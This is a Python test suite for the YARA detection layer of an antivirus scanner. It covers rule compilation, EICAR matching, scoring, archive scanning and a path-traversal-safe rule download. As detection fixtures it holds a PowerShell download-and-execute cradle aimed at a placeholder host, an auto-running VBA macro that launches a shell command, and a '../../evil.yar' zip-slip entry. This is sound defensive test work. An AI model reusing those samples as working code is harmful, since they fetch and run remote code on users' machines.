"""YARA-X layer (engine/yara_rules.py) and its verdict integration."""
from __future__ import annotations

import io
import zipfile
from pathlib import Path

import pytest

yara_x = pytest.importorskip("yara_x")

from aegis import config  # noqa: E402
from aegis.config import Settings  # noqa: E402
from aegis.engine import pipeline, yara_rules  # noqa: E402
from aegis.engine.signatures import SignatureDB  # noqa: E402
from aegis.models import Verdict  # noqa: E402

BUNDLED = config.bundled_data_dir() / "rules" / "yara"


def eicar() -> bytes:
    return ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-" + "TEST-FILE!$H+H*").encode()


@pytest.fixture
def env(tmp_path, monkeypatch):
    monkeypatch.setenv("AEGIS_DATA_DIR", str(tmp_path / "userdata"))
    return Settings(tmp_path / "settings.json"), SignatureDB()


@pytest.fixture
def custom_rules(tmp_path, monkeypatch):
    """Swap the default rule set for one built from a temporary folder."""
    def install(text: str, name: str = "custom.yar"):
        d = tmp_path / "rules"
        d.mkdir(exist_ok=True)
        (d / name).write_text(text, "utf-8")
        rs = yara_rules.RuleSet([d], use_cache=False)
        monkeypatch.setattr(yara_rules, "_default", rs)
        return rs
    return install


# ----------------------------------------------------------------------------- shipped rules
def test_shipped_rules_compile_without_errors():
    rs = yara_rules.RuleSet([BUNDLED], use_cache=False)
    assert rs.available and not rs.errors
    assert len(rs.files) >= 3


def test_shipped_rules_never_contain_contiguous_eicar():
    needle = eicar()
    for p in BUNDLED.glob("*.yar"):
        assert needle not in p.read_bytes(), p


def test_shipped_rules_do_not_match_their_own_files():
    rs = yara_rules.RuleSet([BUNDLED], use_cache=False)
    for p in sorted(BUNDLED.glob("*.yar")):
        res = rs.scan(p.read_bytes())
        assert not res.matches, (p.name, [m.rule for m in res.matches])


def test_eicar_rule_matches_runtime_eicar():
    rs = yara_rules.RuleSet([BUNDLED], use_cache=False)
    res = rs.scan(eicar())
    assert res.hit and res.hard[0].threat_name == "EICAR-Test-File"
    assert res.layer.detail == "test-file/EICAR-Test-File"
    assert not rs.scan(eicar()[:40] + b"..." + eicar()[40:]).matches


def test_powershell_cradle_rule_on_text_and_decoded_content():
    rs = yara_rules.RuleSet([BUNDLED], use_cache=False)
    cradle = b"IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')"
    res = rs.scan(cradle)
    assert [m.rule for m in res.soft] == ["Aegis_PowerShell_Download_Cradle"] and not res.hit
    res = rs.scan(b"harmless", [("decoded script", cradle)])
    assert res.soft[0].where == "decoded script" and "in decoded script" in res.soft[0].text
    assert not rs.scan(b"Write-Host 'hello'; Get-ChildItem").matches


def test_office_autoexec_rule_on_macro_text():
    rs = yara_rules.RuleSet([BUNDLED], use_cache=False)
    vba = b'Sub AutoOpen()\r\n  CreateObject("WScript.Shell").Run "calc"\r\nEnd Sub'
    assert [m.rule for m in rs.scan(b"", [("VBA macro source", vba)]).soft] == ["Aegis_Office_AutoExec_Shell"]
    assert not rs.scan(b'Sub AutoOpen()\r\n MsgBox "hi"\r\nEnd Sub').matches


# ----------------------------------------------------------------------------- loading behaviour
def test_broken_rule_file_is_skipped_and_reported(tmp_path):
    d = tmp_path / "r"
    d.mkdir()
    (d / "good.yar").write_text('rule good { strings: $a = "aegis-good-marker" condition: $a }')
    (d / "bad.yar").write_text("rule bad { condition: this is not yara }")
    rs = yara_rules.RuleSet([d], use_cache=False)
    assert rs.available and any(e.startswith("bad.yar") for e in rs.errors)
    assert [m.rule for m in rs.scan(b"xx aegis-good-marker").matches] == ["good"]


def test_same_rule_names_in_two_files_do_not_clash(tmp_path):
    d = tmp_path / "r"
    (d / "sub").mkdir(parents=True)
    (d / "a.yar").write_text('rule same { strings: $a = "marker-a" condition: $a }')
    (d / "sub" / "a.yara").write_text('rule same { strings: $a = "marker-b" condition: $a }')
    rs = yara_rules.RuleSet([d], use_cache=False)
    assert not rs.errors and len(rs.scan(b"marker-a marker-b").matches) == 2


def test_compiled_rules_cache_is_reused_and_invalidated(tmp_path):
    d, cache = tmp_path / "r", tmp_path / "cache"
    d.mkdir()
    f = d / "x.yar"
    f.write_text('rule one { strings: $a = "marker-one" condition: $a }')
    rs1 = yara_rules.RuleSet([d], cache_dir=cache)
    bins = list(cache.glob("yara-*.bin"))
    assert len(bins) == 1
    rs2 = yara_rules.RuleSet([d], cache_dir=cache)  # loads the serialized rules
    assert [m.rule for m in rs2.scan(b"marker-one").matches] == ["one"]
    f.write_text('rule two { strings: $a = "marker-two" condition: $a }')
    rs3 = yara_rules.RuleSet([d], cache_dir=cache)
    assert [m.rule for m in rs3.scan(b"marker-two").matches] == ["two"]
    assert len(list(cache.glob("yara-*.bin"))) == 1 and rs1.available


def test_no_rules_means_layer_off(tmp_path):
    rs = yara_rules.RuleSet([tmp_path / "missing"], use_cache=False)
    assert not rs.available
    assert yara_rules.scan(b"x", rules=rs) is None
    assert yara_rules.scan(b"x", settings={"engine": {"yara": False}}) is None


# ----------------------------------------------------------------------------- verdict integration
def test_high_confidence_rule_is_a_signature_hit(tmp_path, env, custom_rules):
    custom_rules('rule Test_High { meta: confidence = "high" category = "trojan" threat_name = "Test.High" '
                 'description = "test marker" strings: $a = "aegis-yara-high-marker" condition: $a }')
    settings, db = env
    p = tmp_path / "sample.txt"
    p.write_bytes(b"hello aegis-yara-high-marker bye")
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.MALICIOUS and f.threat_name == "Test.High" and f.category == "trojan"
    assert "yara" in f.layers and f.layers["yara"].hit


def test_soft_rule_adds_heuristic_score_only(tmp_path, env, custom_rules):
    custom_rules('rule Test_Soft { meta: score = 30 tag = "Downloader" strings: $a = "aegis-yara-soft-marker" '
                 'condition: $a }')
    settings, db = env
    p = tmp_path / "sample.txt"
    p.write_bytes(b"aegis-yara-soft-marker")
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.CLEAN  # 30 points alone never flag a file
    assert f.layers["heuristic"].score == 30
    assert any("Test_Soft" in r for r in f.layers["heuristic"].reasons)


def test_yara_hit_inside_archive(tmp_path, env, custom_rules):
    custom_rules('rule Test_High { meta: confidence = "high" strings: $a = "aegis-yara-high-marker" condition: $a }')
    settings, db = env
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("x/inner.txt", b"aegis-yara-high-marker " * 50)  # compressible: not visible in the outer bytes
    p = tmp_path / "a.zip"
    p.write_bytes(b.getvalue())
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.MALICIOUS and f.reasons[0].endswith("a.zip > x/inner.txt")


def test_yara_failure_does_not_break_scan(tmp_path, env, monkeypatch):
    def boom(*a, **k):
        raise RuntimeError("engine exploded")
    monkeypatch.setattr(yara_rules, "scan", boom)
    settings, db = env
    p = tmp_path / "x.txt"
    p.write_text("hello")
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.CLEAN and any("YARA rules could not run" in r for r in f.reasons)


# ----------------------------------------------------------------------------- community rules
def test_download_community_rules_with_fake_http(tmp_path, monkeypatch):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as zf:
        zf.writestr("packages/core/yara-rules-core.yar",
                    'rule Community_Test { meta: author = "someone" score = 40 strings: $a = "community-marker" '
                    'condition: $a }')
        zf.writestr("packages/core/broken.yar", "rule nope {")
        zf.writestr("../../evil.yar", 'rule evil { condition: true }')
        zf.writestr("README.md", "text")
    calls = []

    def fake_get(url):
        calls.append(url)
        return b.getvalue()
    monkeypatch.setattr(yara_rules, "get_default_rules", lambda reload=False: None)
    out = yara_rules.download_community_rules(tmp_path / "community", http_get=fake_get)
    assert calls == [yara_rules.YARAFORGE_CORE_URL]
    names = sorted(Path(f).name for f in out["files"])
    assert names == ["evil.yar", "yara-rules-core.yar"]  # written by base name only, never outside dest
    assert all(Path(f).parent == tmp_path / "community" for f in out["files"])
    assert any(e.startswith("broken.yar") for e in out["errors"])
    rs = yara_rules.RuleSet([tmp_path / "community"], use_cache=False)
    m = rs.scan(b"community-marker").matches
    assert any(x.rule == "Community_Test" and "rule by someone" in x.text for x in m)


def test_download_rejects_non_zip(tmp_path):
    out = yara_rules.download_community_rules(tmp_path / "c", http_get=lambda u: b"not a zip")
    assert not out["ok"]
